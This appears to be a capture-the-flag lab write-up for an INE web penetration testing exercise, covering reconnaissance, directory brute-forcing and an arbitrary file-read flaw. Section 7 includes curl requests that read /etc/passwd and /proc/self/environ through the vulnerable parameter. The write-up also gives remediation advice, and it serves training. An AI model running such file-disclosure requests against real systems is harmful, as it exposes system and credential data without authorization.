# 🌐 INE — Web Application Penetration Testing CTF 1

<div align="center">

[![Platform - INE](https://img.shields.io/badge/Platform-INE%20Security-0078D4?style=flat-square&logo=target)](https://ine.com/)
[![Track - eCPPT](https://img.shields.io/badge/Track-eCPPT%20Preparation-red?style=flat-square&logo=shield)](../README.md)
[![Flags - 5/5](https://img.shields.io/badge/Flags%20Captured-5%20%2F%205-success?style=flat-square&logo=checkmarx)](./README.md)
[![MITRE ATT&CK](https://img.shields.io/badge/MITRE%20ATT%26CK-T1595.002%20%7C%20T1190%20%7C%20T1083%20%7C%20T1005-red?style=flat-square)](https://attack.mitre.org/)
[![CVSS v3.1](https://img.shields.io/badge/Max%20Severity-7.5%20(High)-orange?style=flat-square)](https://nvd.nist.gov/vuln-metrics/cvss/v3-calculator)

</div>

> **Author:** Amar P. (`0XAMAR`) · **Date:** 11 December 2026 · **Scope:** Authorized INE Skill Check Lab (`http://target.ine.local`)  
> **Note on Public Hygiene:** Literal lab flag hashes are redacted in public text (`[REDACTED — verified in lab evidence]`). All commands, outputs, and findings below are cross-checked against the original session screenshots.

---

## 📑 Table of Contents

- [1. Lab Overview & Attack Chain](#1-lab-overview--attack-chain)
- [2. Initial Reconnaissance (`nmap` & `curl`)](#2-initial-reconnaissance-nmap--curl)
- [3. Task 1 — `robots.txt` Investigation](#3-task-1--robotstxt-investigation)
- [4. Task 2 — Sitemap Enumeration (`/sitemap.xml`)](#4-task-2--sitemap-enumeration-sitemapxml)
- [5. Task 3 — Arbitrary File Disclosure via `/view_file?file=`](#5-task-3--arbitrary-file-disclosure-via-view_filefile)
- [6. Task 4 — Directory Enumeration (`gobuster`) & `/special`](#6-task-4--directory-enumeration-gobuster--special)
- [7. Task 5 — System File & Process Metadata Disclosure (`/etc/passwd`)](#7-task-5--system-file--process-metadata-disclosure-etcpasswd)
- [8. Remediation & Defensive Hardening](#8-remediation--defensive-hardening)
- [9. Key Takeaways & Flags Summary](#9-key-takeaways--flags-summary)

---

## 1. Lab Overview & Attack Chain

The **Web Application Penetration Testing CTF 1** skill check evaluates web reconnaissance, metadata inspection, directory brute-forcing, and server-side file disclosure against `http://target.ine.local` (`192.87.60.3`).

| Component | Observed Value |
|---|---|
| **Target URL** | `http://target.ine.local` (`192.87.60.3`) |
| **Web Stack** | Python / Flask behind `gunicorn` (`80/tcp`) |
| **Application Title** | `CTF File Viewer \| Home` |
| **Tools Used** | `getent`, `nmap`, `curl`, `gobuster`, Mozilla Firefox |
| **Wordlist** | `/usr/share/wordlists/dirb/common.txt` |

![INE Web Application Penetration Testing CTF 1 Lab Overview](./Screenshot%202026-12-11%20114630.png)

---

## 2. Initial Reconnaissance (`nmap` & `curl`)

Resolve the target hostname and run a default service/script scan:

```bash
getent hosts target.ine.local
nmap -sV -sC target.ine.local
```

**Observed Output (`192.87.60.3`):**
- `80/tcp open http gunicorn`
- `http-robots.txt: 1 disallowed entry` -> `/view_file/`
- `http-title: CTF File Viewer | Home`
- `HTTPOptions`: `Allow: HEAD, OPTIONS, GET`

![Nmap service and script scan against target.ine.local](./Screenshot%202026-12-11%20115434.png)

Inspecting the homepage in Firefox (`http://target.ine.local/`) reveals a file viewer form (`GET /view_file`) with a `file` selector containing `applicationAttacks.txt`, `malwareAttacks.txt`, `threatVector.txt`, and `vulnerabilities.txt`.

![CTF File Viewer homepage in Firefox](./Screenshot%202026-12-11%20115802.png)

---

## 3. Task 1 — `robots.txt` Investigation

Request `/robots.txt` directly via `curl` or Firefox:

```bash
curl -i http://target.ine.local/robots.txt
```

**Observed Response (`HTTP 200`, `329` bytes):**
- `Disallow: /view_file/`
- `Allow: /view_file?file=applicationAttacks.txt` (and the other three listed `.txt` files)
- Comment disclosing **Flag 1** (`[REDACTED — verified in lab evidence]`)
- `Sitemap: http://target.ine.local/sitemap.xml`

**Key Concept:** `robots.txt` is an advisory file for cooperative crawlers, not an access-control mechanism. `Disallow` entries frequently highlight sensitive routes worth auditing.

---

## 4. Task 2 — Sitemap Enumeration (`/sitemap.xml`)

Follow the sitemap directive discovered in `robots.txt`:

```bash
curl -i http://target.ine.local/sitemap.xml
```

**Observed Output (`HTTP 200`, `application/xml`, `1054` bytes):**
- Lists `/` and the four `/view_file?file=...` URLs with `<lastmod>2025-01-04</lastmod>`.
- Trailing XML comment (`<!-- FLAG2_... -->`) exposes **Flag 2** (`[REDACTED — verified in lab evidence]`).

---

## 5. Task 3 — Arbitrary File Disclosure via `/view_file?file=`

Testing a legitimate file (`http://target.ine.local/view_file?file=applicationAttacks.txt`) returns explanatory text, confirming the `file` GET parameter controls server-side file reads.

Probing relative traversal candidates (`../secret.txt`, `../../secret.txt`, `/secret.txt`, `/app/secret.txt`) returns `HTTP 200` with a **File Not Found** HTML page—illustrating why HTTP status codes alone cannot confirm or rule out file existence.

Testing `secret.txt` directly in the `file` parameter returns **Flag 3** (`[REDACTED — verified in lab evidence]`):

```bash
curl -i 'http://target.ine.local/view_file?file=secret.txt'
```

![Viewing secret.txt via vulnerable file parameter](./Screenshot%202026-12-11%20123309.png)

---

## 6. Task 4 — Directory Enumeration (`gobuster`) & `/special`

Enumerate hidden paths with `gobuster` and `common.txt`:

```bash
gobuster dir -u http://target.ine.local/ -w /usr/share/wordlists/dirb/common.txt
```

**Observed Output (`Gobuster v3.6`):**
```text
/robots.txt           (Status: 200) [Size: 329]
/sitemap.xml          (Status: 200) [Size: 1054]
/special              (Status: 200) [Size: 132]
```

![Gobuster directory scan discovering /special](./Screenshot%202026-12-11%20123632.png)

Browsing to `http://target.ine.local/special` exposes a directory listing titled **Secret Files** containing `readme.txt` and `flag.txt`. Fetching `http://target.ine.local/special/flag.txt` recovers **Flag 4** (`[REDACTED — verified in lab evidence]`).

![/special directory listing in Firefox](./Screenshot%202026-12-11%20123745.png)

---

## 7. Task 5 — System File & Process Metadata Disclosure (`/etc/passwd`)

Reusing the vulnerable `file` parameter with an absolute Linux path confirms arbitrary local file disclosure:

```bash
curl -i 'http://target.ine.local/view_file?file=/etc/passwd'
```

The response displays local system accounts (`root`, `www-data`, `_apt`, etc.) along with a trailing `#FLAG5_...` comment containing **Flag 5** (`[REDACTED — verified in lab evidence]`).

Additional `/proc/self/cmdline` and `/proc/self/environ` probes also returned Gunicorn/Flask runtime metadata (`HOME=/root`), demonstrating the broader confidentiality impact of unrestricted file-read primitives.

---

## 8. Remediation & Defensive Hardening

| Finding | CVSS v3.1 (Estimated) | Remediation |
|---|---|---|
| **Arbitrary Local File Read (`/view_file?file=`)** | **7.5 (High)** | Replace arbitrary path input with an allowlisted key-to-file map; canonicalize paths, enforce a strict base-directory boundary, and reject absolute paths or traversal sequences. |
| **Exposed `/special/` Directory Listing** | **5.3 (Medium)** | Remove sensitive files from web-accessible directories, disable directory indexing, and enforce authentication/authorization on restricted routes. |
| **Secrets in `robots.txt` & `sitemap.xml`** | **3.7 (Low)** | Treat crawler metadata as public; never store sensitive comments, tokens, or internal clues in `robots.txt` or XML sitemaps. |

---

## 9. Key Takeaways & Flags Summary

1. **Never trust HTTP 200 blindly:** Custom "File Not Found" pages can return `200 OK`; always inspect response bodies and sizes.
2. **Metadata is reconnaissance gold:** `robots.txt` and `sitemap.xml` quickly map valid endpoints and parameters before fuzzing.
3. **Allowlist over blocklist:** File-serving endpoints should map fixed identifiers rather than passing user-controlled paths to filesystem APIs.

| Task | Target / Vector | Status |
|---|---|---|
| **Task 1** | `/robots.txt` crawler directive comment | **Flag 1 Captured** (`[REDACTED]`) |
| **Task 2** | `/sitemap.xml` XML comment | **Flag 2 Captured** (`[REDACTED]`) |
| **Task 3** | `/view_file?file=secret.txt` file disclosure | **Flag 3 Captured** (`[REDACTED]`) |
| **Task 4** | `gobuster` -> `/special/flag.txt` | **Flag 4 Captured** (`[REDACTED]`) |
| **Task 5** | `/view_file?file=/etc/passwd` arbitrary file read | **Flag 5 Captured** (`[REDACTED]`) |
